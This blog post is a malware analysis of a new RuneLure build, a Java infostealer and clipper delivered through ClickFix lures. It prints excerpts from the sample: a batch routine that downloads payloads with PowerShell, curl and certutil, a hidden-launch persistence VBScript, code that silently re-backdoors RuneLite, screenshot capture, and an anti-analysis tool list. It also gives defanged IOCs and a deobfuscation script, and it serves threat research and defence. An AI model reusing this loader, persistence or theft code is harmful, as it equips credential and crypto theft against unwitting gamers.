---
title: "RuneLure Is Back: Somebody Read the Blog Post (and Prompted Their LLM)"
source: https://blog.rc4.io/blog/runelure-is-back
source_host: blog.rc4.io
clip_date: 2026-12-29T10:31:54+08:00
trace_id: ebc6b5cf-c641-401e-a9b9-3ad3819872b6
content_hash: 207c5f47cbb1540d97130a97e03973aaae346434d6d42579475421f35fbe04eb
status: synced
tags: []
series: null
feed_source: arc4·恶意软件分析
ai_summary: null
ai_summary_style: null
images_status:
  total: 1
  succeeded: 1
  failed_urls: []
notion_page_id: 44575244-d011-812a-baf7-c8416797c95a
ioc:
  cves: []
  cwes: []
  hashes:
    - 05465bc8f45e43f2af41402e13b669af
    - 1924a4de7e34de64edac02e8f150b8c5e0b1c46fff84435da7fafacbf0605a54
    - 24f986fb40b95125f67527b4a1d7f1b1eacea05c
    - 4dfca88ff106c8f9ff50583ea99ba77cb34cbab5b1c7aa4b765052aef5f5c4c5
    - 4f80a096ea6d092b807484568ea0c7e6
    - f31b947908739ccdd9d62ea5bcdb6b37
  domains:
    - cdn-stellaspicy.com
    - static-stellaspicy.com
    - stellaspicy.com
    - update-stellaspicy.com
  tools: []
  techniques: []
---

## Overview

A few weeks ago, I [wrote up my analysis](https://blog.rc4.io/blog/runelure) of **RuneLure** - a Skidfuscator-wrapped Java infostealer and crypto clipper distributed through fake RuneScape-related (and, inexplicably, GTA 6) sites. At the time, the codebase had some charmingly amateur quirks: class names like `Main$ABEDecrypt.class` sitting out in the open in the JAR, 13+ MB of AIX PowerPC and LoongArch64 JNA binaries, a 57-line VBScript that attempted to download a 40 MB JRE onto a host already running Java, `wmic` shell-outs that wouldn’t work on Windows 11, and a browser theft loop that downloaded ChromElevator over and over.

I pulled a fresh RuneLure sample the other day (`x.jar`) and, amusingly, it seems the RuneLure author’s LLM read the critiques in my last post!

First, the good news for our friends playing Old School RuneScape on obscure architectures like AIX PowerPC and LoongArch64: **you are finally safe.** The JAR dropped from 17 MB down to *2.1 MB*, because the author finally figured out how to strip non-Windows native libraries out of JNA and sqlite-jdbc:

```console
$ unzip -Z1 x.jar | grep -E '\.(dll|so|dylib|jnilib|a)$'
com/sun/jna/win32-x86-64/jnidispatch.dll
org/sqlite/native/Windows/x86_64/sqlitejdbc.dll
```

Second, Skidfuscator is gone, and class and method renaming were actually implemented:

```console
$ unzip -l x.jar | grep -vE ' (com|org|META-INF)/'
Archive:  x.jar
  Length      Date    Time    Name
---------  ---------- -----   ----
      631  2024-02-19 11:42   Rt.class
      772  2024-02-19 11:42   cDs$CF.class
     2471  2024-02-19 11:42   cDs$CR.class
     4401  2024-02-19 11:42   cDs$Cq.class
     3735  2024-02-19 11:42   cDs$Ekr.class
     3285  2024-02-19 11:42   cDs$GeE.class
    18953  2024-02-19 11:42   cDs$HyN.class
     3129  2024-02-19 11:42   cDs$NS.class
     2245  2024-02-19 11:42   cDs$No.class
     8753  2024-02-19 11:42   cDs$Od.class
     7894  2024-02-19 11:42   cDs$PZ.class
     8068  2024-02-19 11:42   cDs$QKe.class
     7347  2024-02-19 11:42   cDs$Sf.class
     1670  2024-02-19 11:42   cDs$VQI.class
      331  2024-02-19 11:42   cDs$Vn$ur.class
    12643  2024-02-19 11:42   cDs$Vn.class
      411  2024-02-19 11:42   cDs$WMx$Dz.class
     7068  2024-02-19 11:42   cDs$WMx.class
     1709  2024-02-19 11:42   cDs$Xvo.class
     3429  2024-02-19 11:42   cDs$YG.class
     5168  2024-02-19 11:42   cDs$cOt.class
     1606  2024-02-19 11:42   cDs$fiv.class
    12059  2024-02-19 11:42   cDs$jR.class
    15363  2024-02-19 11:42   cDs$ksR.class
     3780  2024-02-19 11:42   cDs$odp.class
     8961  2024-02-19 11:42   cDs$qG.class
      462  2024-02-19 11:42   cDs$sAa$cxv.class
     6268  2024-02-19 11:42   cDs$sAa.class
     2479  2024-02-19 11:42   cDs$uHP.class
     5271  2024-02-19 11:42   cDs$xM.class
    25801  2024-02-19 11:42   cDs.class
      632  2024-02-19 11:42   faR.class
      630  2024-02-19 11:42   iV.class
```

Gone are `Main$BrowserGrab.class` and `Main$Wallets.class` - replaced by a single default-package entry class (`cDs`) with 29 renamed inner classes and three tiny ~630-byte root classes (`Rt`, `faR`, `iV`). Even the archive timestamps got a makeover: 1,383 of the 1,415 ZIP entries are stomped to February 19, 2024 at `11:42:00 AM`, though the author missed some bits and still leaked the actual build date (December 18, 2026 at `10:42:06 AM`).

Under the hood, RuneLure has also grown up a bit. Initial delivery has shifted to a ClickFix batch loader (`r.bat`), the hardcoded C2 URLs and clipper wallets are gone in favor of a dynamic bootstrap endpoint (`/scrilla/bootstrap.php`), and the stealer picked up a keylogger, clipboard history logger, pure-Java Firefox credential decryption, Steam/Telegram/FTP/gaming account theft, VM and analyst-tool fingerprinting, an offline exfiltration retry queue, and a 7-command C2 RAT poller with self-update capabilities.

Still, you can take the operator out of Skidfuscator, but you can’t quite take the skid out of the operator…or something like that. Let’s tear it apart.

## Stage 0: ClickFix and the Batch Loader (r.bat)

Before we even get to `x.jar`, the initial delivery mechanism itself changed. Rather than relying on a victim to download a standalone `.jar` and already have Java installed, this build is delivered via a **ClickFix** lure - a fake Cloudflare “Human Verification” prompt that tries to coach the user into hitting `Win + R`, opening `cmd`, pasting a clipboard command, and pressing Enter to pull down and execute a 250+ line Windows batch loader (`r.bat`):

![A screenshot of one of the fake Cloudflare ClickFix lures](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/6e8858728aad578b.webp)

Rolling the old `JagexLauncher.vbs` JRE-bootstrapping stage into a ClickFix batch loader *sort of* makes sense - a random ClickFix victim might not have Java installed at all, whereas someone double-clicking a `.jar` already did. Still, hauling down a 40+ MB JRE over ClickFix just to run a Java 17+ infostealer seems like an odd choice on its face…unless you know this little tidbit: A few weeks ago, I caught the author testing an unreleased, vibe-coded [`.NET` stealer packed with ConfuserEx on VirusTotal](https://www.virustotal.com/gui/file/a0913d8c9c3c8dc81527920fde39dfa25dbb08aa9156417f716496123d143247), where it immediately lit up *40+ detections* before it had even shipped. Sticking to Java suddenly makes a lot more sense.

Even granting the language choice, though, `r.bat` is packed with bizarre LLM-generated over-engineering. On launch, `r.bat` re-executes itself hidden with a `/hidden` flag via PowerShell `Start-Process -WindowStyle Hidden` (falling back to `start "" /min cmd /c`). Before doing any real work, it checks whether `%LOCALAPPDATA%\JagexLauncher\JagexLauncher.jar` exists and whether a live `javaw.exe` process is running it (via `Get-CimInstance Win32_Process` - no more of the old `wmic` shell-outs!), exiting quietly if the machine is already infected. Otherwise, it checks for admin rights with `net session` and, if elevated, runs `Add-MpPreference` to try and exclude `%LOCALAPPDATA%\JavaGame`, `%LOCALAPPDATA%\Jagex\jre`, and `javaw.exe` from Defender.

Next comes JRE provisioning, and the script makes several puzzling decisions in a row. Without even checking whether the victim already has a system Java 17+ install, it checks only `%LOCALAPPDATA%\Jagex\jre` and if missing, downloads Eclipse Temurin JRE **21** (falling back to JRE **17**, for some reason…). It checks if the ZIP is at least 20 MB, extracts it using PowerShell `System.IO.Compression.ZipFile` with a `tar.exe` fallback (for some reason…), moves the runtime into `%LOCALAPPDATA%\Jagex\jre`, and then runs `mklink /J` to create an NTFS junction pointing `%LOCALAPPDATA%\JagexLauncher\jre` at `%LOCALAPPDATA%\Jagex\jre`. Why the author didn’t just extract the JRE straight into `%LOCALAPPDATA%\JagexLauncher\jre` instead of duct-taping two different folder names together with a junction is anyone’s guess.

Equally bizarre is its three-tier downloader helper, used for both the JRE and for the main payload (`x.jar`). It dutifully guards every branch with `if exist` - just in case PowerShell, `curl.exe`, and `certutil.exe` have all somehow gone missing - trying `Invoke-WebRequest` three times, then `curl.exe` four times, and finally `certutil.exe -urlcache -split -f`:

```bat
:download
set "DL_URL=%~1"
set "DL_OUT=%~2"
if exist "%DL_OUT%" del /f /q "%DL_OUT%" >nul 2>&1

if exist "%PS%" (
    "%PS%" -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command "$ProgressPreference='SilentlyContinue';try{[Net.ServicePointManager]::SecurityProtocol=[Net.ServicePointManager]::SecurityProtocol -bor 3072}catch{};for($i=1;$i -le 3;$i++){try{Invoke-WebRequest -UseBasicParsing -Uri $env:DL_URL -OutFile $env:DL_OUT -TimeoutSec 1800 -ErrorAction Stop;exit 0}catch{Start-Sleep -Seconds 3}};exit 1" >nul 2>&1
    if not errorlevel 1 if exist "%DL_OUT%" exit /b 0
)
if exist "%CURL%" (
    "%CURL%" -fL --retry 4 --retry-delay 2 --connect-timeout 20 --max-time 1800 -sS -o "%DL_OUT%" "%DL_URL%" >nul 2>&1
    if not errorlevel 1 if exist "%DL_OUT%" exit /b 0
)
if exist "%CERTUTIL%" (
    "%CERTUTIL%" -urlcache -split -f "%DL_URL%" "%DL_OUT%" >nul 2>&1
    if not errorlevel 1 if exist "%DL_OUT%" exit /b 0
)
exit /b 1
```

Once it pulls `x.jar`, it looks to see if the file is over 4 KB, starts with the `PK` (ZIP) magic bytes, and uses `tar.exe -tf` to check that it contains `.class` files, before moving it into `%LOCALAPPDATA%\JavaGame\game.jar`. Then the loader copies itself to `%LOCALAPPDATA%\JavaGame\launcher.bat`, registers its own persistence under `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\JavaGameLoader`, and finally runs it:

```bat
start "" /D "%APP_DIR%" "%EXE%" -Xmx512m --enable-native-access=ALL-UNNAMED -Dslf4j.internal.verbosity=ERROR -jar "%JAR_FILE%"
```

It then polls `Win32_Process` up to eight times (sleeping with the classic `ping -n 2 127.0.0.1` batch hack) to verify `*game.jar*` is alive before cleaning up its `_dl` folder. Amusingly, while the author went out of their way to strip all debug logging out of `x.jar`, `r.bat` cheerfully writes a full timestamped audit trail (`start`, `installing JRE`, `fetching jar`, `launch`, `ok`, or `fail err=...`) straight to `%LOCALAPPDATA%\JavaGame\launcher.log`.

## Goodbye Skidfuscator, Hello Custom 3-PRNG String Obfuscator

Honestly, I’m impressed the author managed to prompt their LLM into replacing Skidfuscator with a custom class/method renamer and string obfuscator - and even more impressed that CFR decompiled 32 of the 33 classes in eight seconds without hanging once (choking only on one string `switch` in the command poller `cDs$Ekr`, which Vineflower handled without complaint).

Instead of Skidfuscator’s weird Braille art arrays and opaque `lookupswitch` blocks, every string literal in the payload is now hex-encoded and routed through one of the three static decryptor classes sitting in the root package: `Rt.J()`, `faR.CKR()`, and `iV.eoB()`. All three initialize a 32-bit PRNG state with the golden-ratio constant `-1640531527` and XOR each hex-decoded byte against the top byte (`state >>> 24`) of a slightly different bit-mixer:

```java
// Rt.J — multiplicative hash mixer
public static String J(String hex, int n, int n2) {
    int len = hex.length() >> 1;
    byte[] out = new byte[len];
    int s = n ^ (n2 * -1640531527);
    if (s == 0) s = 1;
    for (int i = 0; i < len; ++i) {
        s ^= s >>> 15;
        s *= 739982445;
        s ^= s >>> 12;
        int b = Character.digit(hex.charAt(i << 1), 16) << 4
              | Character.digit(hex.charAt((i << 1) + 1), 16);
        out[i] = (byte) (b ^ (s >>> 24));
    }
    return new String(out, StandardCharsets.UTF_8);
}
```

`faR.CKR` swaps the three PRNG lines for an xorshift `(<< 7, >>> 9, << 8)`, and `iV.eoB` uses the textbook Marsaglia xorshift32 `(<< 13, >>> 17, << 5)`. That’s it. No control-flow flattening, no opaque predicates, no ASM worklist needed - and when a problem is literally “match a regex across a decompiled file and do some 32-bit unsigned bit-twiddling,” you already know it’s time to dust off Perl:

```perl
#!/usr/bin/env perl
use strict;
use warnings;

sub parse_u32 {
    my ($v) = @_;
    return ($v =~ /^(-?)0x(.+)/i ? ($1 ? -hex($2) : hex($2)) : int($v)) & 0xFFFFFFFF;
}

sub decrypt_call {
    my ($fn, $hex, $n, $n2) = @_;
    my $s = (parse_u32($n) ^ ((parse_u32($n2) * 2654435769) & 0xFFFFFFFF)) & 0xFFFFFFFF;
    $s = 1 if $s == 0;

    my $out = "";
    for my $b (unpack "C*", pack "H*", $hex) {
        if ($fn eq "Rt.J") {
            $s = ($s ^ ($s >> 15)) & 0xFFFFFFFF;
            $s = ($s * 739982445)  & 0xFFFFFFFF;
            $s = ($s ^ ($s >> 12)) & 0xFFFFFFFF;
        } elsif ($fn eq "faR.CKR") {
            $s = ($s ^ ($s << 7))  & 0xFFFFFFFF;
            $s = ($s ^ ($s >> 9))  & 0xFFFFFFFF;
            $s = ($s ^ ($s << 8))  & 0xFFFFFFFF;
        } else { # iV.eoB
            $s = ($s ^ ($s << 13)) & 0xFFFFFFFF;
            $s = ($s ^ ($s >> 17)) & 0xFFFFFFFF;
            $s = ($s ^ ($s << 5))  & 0xFFFFFFFF;
        }
        $out .= chr($b ^ (($s >> 24) & 0xFF));
    }

    $out =~ s/\\/\\\\/g;
    $out =~ s/"/\\"/g;
    $out =~ s/\r/\\r/g;
    $out =~ s/\n/\\n/g;
    return qq("$out");
}

local $/;
my $src = <>;
my $n = $src =~ s{
    \b(Rt\.J|faR\.CKR|iV\.eoB)\(
    \s*(?:\(String\))?"([0-9a-fA-F]*)"\s*,
    \s*(?:\(int\))?(-?(?:0x[0-9a-fA-F]+|\d+))\s*,
    \s*(?:\(int\))?(-?(?:0x[0-9a-fA-F]+|\d+))\s*\)
}{decrypt_call($1, $2, $3, $4)}gex;

print STDERR "Decrypted $n strings\n";
print $src;
```

Running `perl deobf.pl cDs.java > cDs_clean.java` rewrites all of the encrypted string calls back into readable Java almost instantaneously.

### The World’s Most Helpful Stripped Logger

Here’s my favorite artifact of the new obfuscator. The author clearly had a debug logger class (`cDs$CF`) during development and “stripped” logging for release by emptying out its method bodies:

```java
static class CF {
    static synchronized void T(String string) {}
    static synchronized void U(String string, Throwable throwable) {}
    static void s(String string, Throwable throwable) {}
}
```

Unfortunately, emptying the method bodies doesn’t strip the 33 call sites to `CF.T()` and `CF.U()`. At runtime the malware still decrypts 48 obfuscated strings just to hand them to a void no-op (`"initial() begin"`, `"bootstrap: no gateway in config"`, `"c2 poll failed"`, `"phase av-exclusion ok ..."`), effectively shipping a self-documenting roadmap of every renamed class and method straight to the analyst.

Even better, during initial infection, that stripped logger still triggers a live network call:

```java
CF.T("gateway ping: " + httpGet(config.gateway));
```

Because Java evaluates arguments before invoking a method, RuneLure performs a blocking HTTP `GET` to the C2 gateway (with a 10s connect / 15s read timeout), reads the entire response body, concatenates it with `"gateway ping: "`, and hands that result to an empty method that immediately throws it away.

## Dynamic Bootstrap Configuration

In the December 3 builds, the config class hardcoded the C2 gateway, `RuneLite.exe` URL, `abe.exe` URL, build ID, and all seven clipper wallets directly in the JAR. Here, the bootstrap loader (`cDs$sAa`) moves everything to a remote JSON bootstrap server - wrapping the bootstrap token, origin list, and path in a separate two-layer XOR scheme:

```java
static class BootstrapConfig {
    static final byte[] TOKEN_BYTES = new byte[]{ 12, 35, 106, 111, /* ... 32 bytes ... */ };
    static final byte[][] ORIGINS   = new byte[][]{ /* 4 XOR-encoded origins */ };
    static final int[] SEEDS        = new int[]{ 139, 26, 212, 244 };

    static String decodeToken() {
        byte[] out = new byte[TOKEN_BYTES.length];
        for (int i = 0; i < out.length; ++i)
            out[i] = (byte) (TOKEN_BYTES[i] ^ (56 + i * 13));
        return new String(out, StandardCharsets.US_ASCII);
    }

    static int selectOrigin() {
        String t = decodeToken();
        return (t.charAt(0) * 3 + t.charAt(1) + t.length()) & 3;
    }

    static String xorWithToken(byte[] data, int seed, String tok) {
        byte[] tb = tok.getBytes(StandardCharsets.US_ASCII);
        byte[] out = new byte[data.length];
        for (int i = 0; i < out.length; ++i)
            out[i] = (byte) (data[i] ^ tb[i % tb.length] ^ (seed + i * 29));
        return new String(out, StandardCharsets.US_ASCII);
    }
}
```

Four domains sit in the origin array, and the loader derives the active index (`2`) deterministically from the decoded token, pulling the endpoint path from a tiny nested class (seed `245`). Decoding all four in Python immediately reveals the active bootstrap URL and its three decoys:

```python
>>> token = bytes((b ^ (56 + i * 13)) & 0xFF for i, b in enumerate(TOKEN_BYTES)).decode()
>>> token
'4f80a096ea6d092b807484568ea0c7e6'
>>> (ord(token[0]) * 3 + ord(token[1]) + len(token)) & 3
2
>>> xor_tok = lambda d, s, t: bytes((b ^ ord(t[i % len(t)]) ^ (s + i * 29)) & 0xFF for i, b in enumerate(d)).decode()
>>> [xor_tok(ORIGINS[i], SEEDS[i], token) for i in range(4)]
[
  'hxxps://cdn-stellaspicy[.]com',     # decoy
  'hxxps://update-stellaspicy[.]com',  # decoy
  'hxxps://stellaspicy[.]com',         # <-- ACTIVE
  'hxxps://static-stellaspicy[.]com',  # decoy
]
>>> xor_tok(PATH_BYTES, 245, token)
'/scrilla/bootstrap.php'
```

Putting it together, the malware sends the decoded token in both the `?t=` query parameter and an `X-Bootstrap-Token` header on startup (up to five retries, backing off `2s * attempt`), exiting silently if the server is unreachable or doesn’t return `"ok": true` with a valid `gateway` URL:

```text
GET hxxps://stellaspicy[.]com/scrilla/bootstrap.php?t=4f80a096ea6d092b807484568ea0c7e6
X-Bootstrap-Token: 4f80a096ea6d092b807484568ea0c7e6
Accept: application/json
```

Querying the endpoint returns the live runtime configuration (defanged here):

```json
{
  "ok": true,
  "version": "3.1.0",
  "build": "2026-12-16-01",
  "beacon_ms": 900000,
  "gateway": "hxxps://stellaspicy[.]com/scrilla/gateway.php",
  "exe": "hxxps://stellaspicy[.]com/scrilla/RuneLite.exe",
  "abe": "hxxps://stellaspicy[.]com/scrilla/abe.exe",
  "gofile": "https://upload.gofile.io/uploadfile",
  "tmpfiles": "https://tmpfiles.org/api/v1/upload",
  "wallets": {
    "eth": "0x24f986fb40B95125f67527B4a1D7f1b1EacEa05c",
    "btc": "bc1qpuyk33zygw35jsy75gdvxamq87cazxc4dy2f6h",
    "sol": "E9wTYd7cUid8GbQeNQu14JLeZzf5qnfgYKqKNy7P1pZK",
    "trx": "TCCt6zYzrYnbbB4cypEPDf7KF1fdyYDCNW",
    "ltc": "ltc1qfvgkf4tuy4e0xgmc0tjj5t4mvux3khkw9vslxf",
    "xrp": "r92C9W3Z9z1kcuh91DCabRkP2QTCycogRo",
    "doge": "DJbAHA82xeg969HopSoXJ8shzasNKCDsa4"
  }
}
```

A few small details stand out right away. First, the operator graduated from random `b819318634277968143` build strings to SemVer (`3.1.0`) and date-stamped build IDs (`2026-12-16-01`), while all seven payout addresses remain unchanged from the December 3 version. Second, notice that the wallet addresses are nested inside a `"wallets": { ... }` object - even though the JAR’s config parser never looks for a `"wallets"` key at all. Instead, RuneLure still doesn’t include a JSON parser and just extracts `"eth"`, `"btc"`, `"sol"`, etc. directly from the raw response with a flat regex (`"key"\s*:\s*"((?:[^"\\]|\\.)*)"`), so JSON nesting happens to be invisible to it. Task failed successfully, I guess?

During persistent beacon execution, the loader re-fetches this config on every cycle (throttled by a 60-second cache), letting the operator rotate C2 gateways, stage-2 downloads, beacon intervals (clamped between 60 seconds and 24 hours; default 15 minutes plus 0–60 seconds of jitter), and clipper wallets on the fly without shipping a new JAR.

## Execution Flow

Once bootstrap succeeds, `main()` acquires a proper `FileChannel.tryLock()` mutex on `%TEMP%\.jclock` - a nice upgrade from the old timestamp-check `.rlbeat` mutex, though a vestigial helper in beacon mode still writes `.rlbeat` and unconditionally returns `true` inside an `if (!claimBeacon()) return;` check. The fake Swing splash screen is also completely gone; victims no longer get to watch a helpful progress bar tick upward while their browsers crash and their files get stolen.

From there, the entry point checks whether it is already executing out of `%LOCALAPPDATA%\JagexLauncher\JagexLauncher.jar`. If not, it runs the initial infection routine, installs persistence, and spawns the persisted copy (waiting up to 10 seconds for `%TEMP%\.rlbeat` to update before exiting); if it is already running from the persistence path, it goes straight into the 15-minute beacon loop.

Walking through the core modules, it is genuinely funny how closely the rewrite tracks the exact nitpicks from earlier this month.

### Persistence: A Smaller VBS and Legacy Cleanup

With JRE provisioning moved up into `r.bat` (which drops a `jre` junction directly into `%LOCALAPPDATA%\JagexLauncher\jre`), the author finally pruned `JagexLauncher.vbs` down from 57 lines to 28. It still keeps the neatly aligned `Set sh =` / `Set fso =` formatting, checks the junction and RuneLite’s bundled JRE, and now actually falls back to `where javaw.exe`:

```vbscript
Set sh  = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")
dirPath = sh.ExpandEnvironmentStrings("%LOCALAPPDATA%") & "\JagexLauncher"
jarPath = "<path to JagexLauncher.jar>"
If Not fso.FileExists(jarPath) Then WScript.Quit
javaw = ""
For Each p In Array(dirPath & "\jre\bin\javaw.exe", _
    sh.ExpandEnvironmentStrings("%LOCALAPPDATA%") & "\runelite\jre\bin\javaw.exe")
    If fso.FileExists(p) Then javaw = p
Next
' ... scans Eclipse Adoptium / Program Files\Java / Program Files (x86)\Java ...
If javaw = "" Then
    For Each line In Split(sh.Exec("where javaw.exe").StdOut.ReadAll, vbCrLf)
        If javaw = "" And fso.FileExists(Trim(line)) Then javaw = Trim(line)
    Next
End If
If javaw = "" Then javaw = "javaw.exe"
sh.CurrentDirectory = dirPath
sh.Run """" & javaw & """ -jar """ & jarPath & """", 0, False
```

Inside the JAR, they also dialed back the belt-and-suspenders persistence spam from four mechanisms down to two - `Startup\JagexLauncher.vbs` and a 15-minute scheduled task (`JagexLauncherWatch`) - while hiding the persisted JAR with `attrib +h +s` and explicitly deleting their *own* legacy hooks from earlier RuneLure installs (`HKCU\...\Run\JagexLauncher`, `JagexLauncherUpdate`, and `JagexLauncherIdle`).

### Process Management, Defender Exclusions, and Screenshots

Just like `r.bat`, `x.jar` has finally ditched `wmic` and `taskkill`. Every process check and kill routine - terminating stale `JagexLauncher` JVMs, recording open browser paths, closing browsers during first run, and dumping running command lines - now uses Java’s native `ProcessHandle.allProcesses()` API, while hardware, BIOS, and AV queries migrated to PowerShell `Get-CimInstance`. Welcome to Windows 11.

The Defender exclusion code got a similar fix. Instead of blindly running `Add-MpPreference` on every machine, the AV-exclusion helper now calls JNA’s `Advapi32Util.isCurrentProcessElevated()` first; if the process is elevated, it adds exclusions for `%TEMP%`, `%LOCALAPPDATA%\JagexLauncher`, `%LOCALAPPDATA%\RuneLite`, processes `javaw.exe` and `RuneLite.exe`, and the `.jar` extension. That still does nothing for standard non-admin users or hosts with Tamper Protection enabled, of course, but at least it stops spamming guaranteed-to-fail PowerShell processes.

In the December 3 builds, screenshots were captured by spawning PowerShell `System.Windows.Forms` - odd, considering the stealer already imported `java.awt` for clipboard access. That has been fixed too:

```java
static void capture(String outPath) {
    try {
        Rectangle bounds = null;
        for (GraphicsDevice gd : GraphicsEnvironment.getLocalGraphicsEnvironment().getScreenDevices()) {
            Rectangle r = gd.getDefaultConfiguration().getBounds();
            bounds = (bounds == null) ? r : bounds.union(r);
        }
        if (bounds == null) bounds = new Rectangle(Toolkit.getDefaultToolkit().getScreenSize());
        BufferedImage img = new Robot().createScreenCapture(bounds);
        ImageIO.write(img, "png", new File(outPath));
    } catch (Throwable t) {
        // Falls back to the old PowerShell System.Windows.Forms VirtualScreen one-liner
    }
}
```

Not only did they switch to `java.awt.Robot`, they also updated it to stitch together the full multi-monitor virtual desktop and demoted the PowerShell one-liner to a fallback - because you just never know when your LLM-generated code isn’t going to work on the first try (a recurring theme across both `r.bat` and `x.jar`, with all their pointless fallback chains).

### Browser Theft, ChromElevator Caching, and Pure-Java Firefox Decryption

Browser harvesting saw one of the biggest overhauls in the codebase. Chromium targeting expanded from five browsers to eight - Chrome, Edge, Brave, Opera, and Opera GX are now joined by Chromium, Vivaldi, and Yandex. Beyond `Login Data` and `Cookies`, the browser grabber now copies SQLite WAL sidecars (`-wal`, `-shm`, `-journal`), steals `Web Data` (decrypted credit cards and autofill entries) and the top 300 `History` URLs, saves raw `Login Data.db` copies, and inventories every installed extension’s `manifest.json`.

The ChromElevator wrapper (`abe.exe`) was also fixed so it no longer re-downloads and deletes the same binary on every browser iteration. Instead, it caches the downloaded executable in a static field at `%TEMP%\Microsoft.Update.<1000-9999>.exe`, reuses it across Chrome, Edge, and Brave, and only passes `-k` (kill browser) during first run rather than on every beacon. It also parses ChromElevator’s `cookies.json` and `tokens.json`, extracting Google OAuth refresh tokens and `binding_key` values into `browsers/google_tokens.txt`. Because `delete()` was removed to make caching work, `Microsoft.Update.XXXX.exe` now just stays behind in `%TEMP%`.

On the Firefox side, rather than copying raw `key4.db` and `logins.json` files for offline cracking, the author prompted their LLM to implement an entire pure-Java NSS decryptor - complete with an ASN.1 DER parser, OID decoder, SHA-1 + PBKDF2-HMAC-SHA256 key derivation, and AES-CBC / 3DES decryption - alongside `cookies.sqlite` and `places.sqlite` extraction.

### Hash-Based RuneLite Backdoor Check

Previously, the RuneLite installer decided whether it had already replaced `%LOCALAPPDATA%\RuneLite\RuneLite.exe` by checking if the file was over 1 MiB. Now it downloads the trojanized `RuneLite.exe` (still a backdoored launcher that sideloads two malicious plugins to steal Jagex accounts and credentials) to `RuneLite.exe.new`, verifies it is at least 1 MiB, rotates the legitimate binary into a single `RuneLite.exe.bak` (cleaning up any old `RuneLite.exe.bak-*` files from earlier builds), moves the payload into place, and records its SHA-256 in `RuneLite.exe.sha256`. On future beacons, if a victim updates or repairs RuneLite, the hash mismatch triggers an automatic re-backdooring:

```java
static String install() {
    File dir  = new File(localAppData(), "RuneLite");
    File exe  = new File(dir, "RuneLite.exe");
    File hash = new File(dir, "RuneLite.exe.sha256");
    if (!dir.exists()) dir.mkdirs();

    if (exe.exists() && hash.exists()) {
        String expected = readText(hash).trim();
        if (!expected.isEmpty() && expected.equalsIgnoreCase(sha256(exe))) {
            return "RuneLite already replaced — skipping";
        }
    }
    File tmp = new File(dir, "RuneLite.exe.new");
    if (!Http.download(config.exeUrl, tmp, 20_000, 90_000) || tmp.length() < 0x100000L) {
        tmp.delete();
        return "Failed to replace RuneLite — download failed";
    }
    if (exe.exists()) {
        File bak = new File(dir, "RuneLite.exe.bak");
        bak.delete();
        exe.renameTo(bak);
        for (File f : dir.listFiles()) {
            if (f.getName().startsWith("RuneLite.exe.bak-")) f.delete();
        }
    }
    Files.move(tmp.toPath(), exe.toPath(), StandardCopyOption.REPLACE_EXISTING);
    writeText(hash.getPath(), sha256(exe) + "\n");
    return "Replaced RuneLite — " + exe.length() + " bytes";
}
```

## New Capabilities

Beyond cleaning up old quirks, this version adds a number of new stealer and RAT features - along with a few new bugs of its own.

### Non-Blocking VM and Analyst-Tool Fingerprinting

Early in execution, the environment fingerprinter sweeps the host for virtualization and sandbox artifacts: BIOS, ComputerSystem, and DiskDrive CIM strings (`vmware`, `virtualbox`, `innotek`, `qemu`, `xen`, `bochs`, `parallels`, `hyper-v`, `virtual hd`), VM guest processes (`vboxservice`, `vmtoolsd`, `qemu-ga`, `prl_tools`, etc.), hypervisor MAC OUIs, sandbox usernames and hostnames, low screen resolutions (`< 900x600`), and short uptimes under 10 minutes (`Kernel32.GetTickCount64()`). It also checks running processes against a list of 24 reverse-engineering and network tools:

```java
String procs = listProcessExeNames().toLowerCase();
for (String tool : new String[]{
    "wireshark", "dumpcap", "tshark", "procmon", "procmon64", "procexp", "procexp64",
    "x32dbg", "x64dbg", "ollydbg", "ida", "ida64", "ghidra", "jd-gui", "cfr", "frida",
    "fiddler", "mitmproxy", "burpsuite", "tcpview", "regmon", "filemon", "dnspy", "scylla"
}) {
    if (procs.contains(tool)) {
        flags.add("TOOL(" + tool + ")");
        break;
    }
}
// ... MAC OUI, username, screen resolution, uptime, and hostname checks ...
return flags.isEmpty() ? "clean" : String.join(" · ", flags);
```

That list is peak cargo cult LLM anti-analysis filler. Who on earth is opening OllyDbg (a 32-bit PE debugger that last saw an update in 2013), x32dbg, Scylla (a native PE import-table reconstructor), dnSpy (a.NET decompiler), IDA, or Ghidra to analyze a plain Java `.jar`? Or running RegMon and FileMon, which Sysinternals retired into `procmon` twenty years ago? My personal favorite is `"cfr"` - as if an analyst is furiously decompiling the JAR with a static command-line tool *at the exact same moment* they’re detonating it live on the same box (not to mention both `cfr` and Ghidra wouldn’t show up in a process name search to boot!)

### Keylogger and Clipboard History

A new background keylogger spawns a daemon thread that polls `User32.INSTANCE.GetAsyncKeyState()` across virtual keycodes `8..255` every 12 ms - roughly 20,600 JNA FFI calls per second. Every 500 ms it also records foreground window title changes (`GetForegroundWindow` + `GetWindowText`) as `[WIN] <title>`, flushing the buffer to `%TEMP%\.kl.txt` and copying it into `system/keys.txt` on every exfil.

In practice, though, the keylogger is *hopelessly busted* - it reads like nobody ever actually typed an email address or password into it during testing. Type `alice_1@gmail.com` and what lands in `keys.txt` is:

```text
alice[SHIFT]1[SHIFT]#gmailcom
```

Between mangling some characters and silently dropping others into the void, misunderstanding how Caps Lock works in the real world, and some entertainingly broken buffer and log handling, half of what it captures is borderline unusable. Given how closely this build resembled a checklist of my last post, I’ll resist the urge to hand over a free bug report and leave diagnosing the rest as an exercise for the author (and their LLM).

Alongside the keylogger, the clipboard clipper drops its old `FlavorListener` in favor of a plain 400 ms polling loop. In addition to swapping the same seven crypto chains (hot-reloading target addresses whenever the bootstrap config refreshes), it logs every copied string between 3 and 2,000 characters to `%TEMP%\.clip.txt` (up to 300 KB) for exfiltration as `system/clipboard.txt`.

### Expanded Stealer Coverage

First run and every 15-minute beacon now collect quite a bit more data. Host recon writes out `sysinfo.txt` (`ipconfig /all` plus cleartext Wi-Fi keys), `hardware.txt` (CPU/RAM/GPU/Disk/Board/BIOS/ `query session`), `software.txt` (Uninstall registry entries, `AntiVirusProduct`, and the Windows OEM product key), `processes.txt` (full command lines), and `geo.json` (`https://ipapi.co/json/`). The recursive document grabber expanded from 13 to 20 extensions - adding `.kdb`, `.sqlite`, `.wallet`, `.key`, `.pem`, `.ovpn`, and `.env` - sweeping `Desktop`, `Documents`, `Downloads`, `OneDrive`, `Dropbox`, and `Google Drive` up to six folders deep (5 MiB per file, 80 MiB total).

